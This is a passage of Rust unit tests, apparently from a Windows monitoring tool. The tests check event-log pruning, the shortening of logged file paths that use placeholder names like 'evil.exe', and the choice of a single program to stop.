        fs::write(dir.join("events.old.jsonl"), &mixed).unwrap();
        prune_log(&dir).unwrap();
        for name in ["events.jsonl", "events.old.jsonl"] {
            assert_eq!(texts(&dir.join(name)), ["mshta was started: reason", "new"], "{name}");
        }
        fs::write(&log, (0..2100).map(|i| line(0, &i.to_string())).collect::<String>()).unwrap();
        prune_log(&dir).unwrap();
        let kept = texts(&log);
        assert_eq!((kept.len(), kept[0].as_str(), kept[1999].as_str()), (2000, "100", "2099"), "the newest stay");
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn logged_paths_leave_out_the_user_and_the_middle() {
        let users = win::known_folder(&FOLDERID_UserProfiles).unwrap();
        for (path, wanted) in [
            (users.join(r"ann\Downloads\evil.exe"), r"~\Downloads\evil.exe"),
            (users.join(r"ann\AppData\Local\Temp\a\b\evil.exe"), r"~\AppData\…\b\evil.exe"),
            (r"C:\ProgramData\evil.exe".into(), r"C:\ProgramData\evil.exe"),
            (r"D:\one\two\three\four\evil.exe".into(), r"D:\one\…\four\evil.exe"),
        ] {
            assert_eq!(brief(&path), wanted);
        }
    }

    #[test]
    fn nothing_is_stopped_unless_one_program_fits() {
        let (a, b) = (Path::new("a.exe"), Path::new("b.exe"));
        assert_eq!(only_program([a, a].into_iter()), Some(a));
        assert_eq!(only_program([a, b].into_iter()), None);
        assert_eq!(only_program([].into_iter()), None);
    }
}
